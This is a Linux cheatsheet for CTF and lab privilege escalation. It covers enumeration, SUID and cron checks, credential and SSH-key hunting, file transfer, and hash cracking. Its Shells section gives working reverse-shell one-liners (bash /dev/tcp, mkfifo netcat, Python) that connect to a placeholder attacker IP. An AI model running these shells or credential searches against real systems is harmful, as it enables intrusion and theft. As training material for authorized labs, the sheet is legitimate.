# Linux CTF Cheatsheet

Quick commands for CTFs and lab boxes (TryHackMe, HTB, Vulnhub). Lab/authorized targets only. Not every tool is on every box — `command -v <tool>` tells you what's there.

Goes with the **How to Approach a CTF** guide: that's the method, this is the lookup.

## Core & Navigation

| Task | Command |
|---|---|
| Where am I | `pwd` |
| List everything, hidden too | `ls -lah` |
| Change directory | `cd /path/to/dir` |
| Where does a command live | `command -v <cmd>` / `which <cmd>` |
| Help | `man <cmd>` / `<cmd> --help` |
| Who am I / my groups | `whoami` / `id` / `groups` |
| Command history | `history` |
| Env vars | `printenv` / `env` |
| PATH, one per line | `printf '%s\n' "$PATH" \| tr ':' '\n'` |
| Clear screen | `clear` |

## Searching & Files

- Find a file by name: `find / -iname '*flag*' 2>/dev/null`
- Find config/cred-ish files: `find /etc /opt /var/www -type f \( -iname '*.conf' -o -iname '*.ini' -o -iname '*.env' \) 2>/dev/null`
- Grep contents for the usual suspects: `grep -RniE 'password|secret|token|flag' /path 2>/dev/null`
- Read a file: `cat file` · `less file` · `head -n 20 file` · `tail -n 50 file`
- Tail a live log: `tail -f /var/log/syslog` (path varies)
- Permissions / details: `ls -l file` · `stat file`
- What kind of file is this: `file filename`
- Hash it: `sha256sum filename`
- Changed in the last 2 days: `find / -type f -mtime -2 2>/dev/null`

## System & Users

- OS / kernel: `cat /etc/os-release` · `uname -a`
- Hostname: `hostnamectl`
- Kernel + arch (for kernel exploits): `uname -r` · `uname -m`
- CPU / RAM: `lscpu` · `free -h`
- Disks / mounts: `df -hT` · `lsblk -f` · `findmnt`
- Who's logged in: `who` · `w`
- All users: `cat /etc/passwd`
- Users that can actually log in: `awk -F: '$7 !~ /(nologin|false)$/ {print $1 ":" $7}' /etc/passwd`
- Groups: `cat /etc/group`
- Installed packages: `dpkg -l` (Debian) · `rpm -qa` (RHEL)

## Privilege Escalation

The goal is root. Run the quick manual checks first, then an automated script. If you can run some binary as root or it's SUID, check **[GTFOBins](https://gtfobins.github.io)** — it'll give you the exact command to pop a root shell.

### Sudo & groups

- **`sudo -l`** — what can I run as root? Check this first, every time.
- Sudo version (old ones have CVEs): `sudo --version`
- My groups: `id` · `groups`
- Interesting groups to be in: `getent group sudo wheel adm docker lxd disk` — `docker`/`lxd` are basically instant root.

### SUID / SGID / capabilities

- SUID binaries: `find / -type f -perm -4000 -ls 2>/dev/null`
- SGID binaries: `find / -type f -perm -2000 -ls 2>/dev/null`
- Capabilities: `getcap -r / 2>/dev/null`
- World-writable files: `find / -type f -perm -0002 -ls 2>/dev/null`
- World-writable dirs: `find / -type d -perm -0002 -ls 2>/dev/null`

Anything in that SUID list that isn't a standard binary → straight to GTFOBins.

### Cron & services

- My cron: `crontab -l`
- System cron: `ls -lah /etc/cron* /var/spool/cron 2>/dev/null` · `cat /etc/crontab`
- Services: `systemctl list-units --type=service --all`
- Timers: `systemctl list-timers --all`
- Processes: `ps auxww`
- **pspy** catches cron jobs and processes firing without needing root — run `./pspy64` and watch for a root job touching a file you can write: <https://github.com/DominicBreuker/pspy>
- A script that root runs on a timer and you can edit = root.

### PATH, writable spots, mounts

- PATH clearly: `printf '%s\n' "$PATH" | tr ':' '\n'`
- Trace a path's permissions: `namei -l /path/to/file`
- Writable dirs in your PATH:

  ```bash
  IFS=: read -r -a dirs <<< "$PATH"
  for d in "${dirs[@]}"; do
    [ -d "$d" ] && [ -w "$d" ] && printf 'Writable PATH dir: %s\n' "$d"
  done
  ```

- Mounts: `findmnt`
- NFS exports — `no_root_squash` is the one you want: `cat /etc/exports 2>/dev/null` · `showmount -e <host>`

### Creds lying around

- Config/backup files: `find /home /var/www /opt /etc -type f \( -name '.env' -o -iname '*config*' -o -iname '*backup*' \) 2>/dev/null`
- Grep for passwords: `grep -RniE 'pass(word)?|secret|api[_-]?key|token' /home /var/www /opt 2>/dev/null`
- SSH keys: `find /home -maxdepth 3 -type f -path '*/.ssh/*' -ls 2>/dev/null`
- Use a key you found: `chmod 600 id_rsa && ssh -i id_rsa user@<target>`
- Shell history (people paste passwords into commands): `find /home -maxdepth 2 -type f \( -name '.*history' -o -name '*_history' \) -ls 2>/dev/null`
- Secrets in env: `env | sort`

Found a password? Try it everywhere — other users, other services, the next box. Reuse is everywhere.

### Automated enum

Run these *after* the manual checks so you know what the script is pointing at:

- **LinPEAS** — the big one, flags everything in red/yellow: `./linpeas.sh | tee linpeas.txt` (<https://github.com/peass-ng/PEASS-ng>)
- **LinEnum** — lighter: `./LinEnum.sh`
- **pspy** — for the cron/process angle (above)

## Network

- Interfaces: `ip -br addr`
- Routes: `ip route`
- ARP/neighbors: `ip neigh`
- Listening ports: `ss -tulpn` · `ss -antp`
- Ports ↔ processes: `sudo lsof -i -P -n`
- DNS: `cat /etc/resolv.conf`
- Ping: `ping -c 4 <host>`
- Is a port open: `nc -vz <host> <port>`
- HTTP headers: `curl -I http://<host>/`
- Grab a file: `wget http://<host>/file` · `curl -O http://<host>/file`
- Sweep an internal subnet once you're on the box: `for i in $(seq 1 254); do ping -c1 -W1 10.10.10.$i | grep "bytes from"; done`

## Shells

### Reverse shells (run on target; you catch with `nc -lvnp 4444`)

```bash
# Bash
bash -i >& /dev/tcp/YOUR_IP/4444 0>&1
# Netcat with no -e (mkfifo)
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc YOUR_IP 4444 >/tmp/f
# Python3
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("YOUR_IP",4444));[os.dup2(s.fileno(),f) for f in(0,1,2)];import pty;pty.spawn("/bin/bash")'
```

Can't remember them? **revshells.com** builds any of them for you.

### Make the shell usable (TTY upgrade)

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'   # spawn a real shell
# Ctrl-Z to background it
stty raw -echo; fg                                # then press Enter twice
export TERM=xterm
```

Now you get tab-complete, arrow keys, and Ctrl-C won't kill the shell.

## Moving files around

```bash
# Host files from your box (run where your tools are):
python3 -m http.server 80
#   then on the target:
wget http://YOUR_IP/linpeas.sh        # or curl -O ...

# Over SSH:
scp ./file user@<target>:/tmp/

# Netcat (start the receiver first):
#   receiver:  nc -lvnp 4444 > file
#   sender:    nc YOUR_IP 4444 < file

# Small file through any shell with base64:
base64 -w0 file                       # copy the output
echo '<base64>' | base64 -d > file    # paste on the other side
```

## Cracking (on your own machine)

Only hashes you pulled from the lab, cracked locally.

```bash
sudo gunzip /usr/share/wordlists/rockyou.txt.gz        # rockyou ships zipped on Kali

unshadow passwd.txt shadow.txt > unshadowed.txt        # combine /etc/passwd + /etc/shadow
john --wordlist=/usr/share/wordlists/rockyou.txt unshadowed.txt

hashcat -m 1800 hash.txt /usr/share/wordlists/rockyou.txt   # -m 1800 = sha512crypt
hashid '<hash>'                                        # don't know the type? identify it
```

## One-liners worth keeping

- Base64 decode / encode: `base64 -d` · `base64 -w0`
- Hex dump: `xxd file | head`
- Strip Windows line endings: `sed -i 's/\r$//' script.sh`
- Root-owned but world-writable: `find / -user root -type f -perm -0002 -ls 2>/dev/null`
- Changed in last 24h: `find / -type f -mmin -1440 2>/dev/null`
- Do I have these: `command -v python3; command -v gcc; command -v curl; command -v nc`
- Watch and save at once: `<command> | tee out.txt`

## First commands on any box

```bash
nmap -sC -sV -oN nmap.txt <target>
feroxbuster -u http://<target> -w /usr/share/seclists/Discovery/Web-Content/common.txt
smbclient -L //<target>/ -N      # null-session shares
enum4linux -a <target>
```

Scan only what's yours in the CTF. Double-check the target IP before you fire anything off.
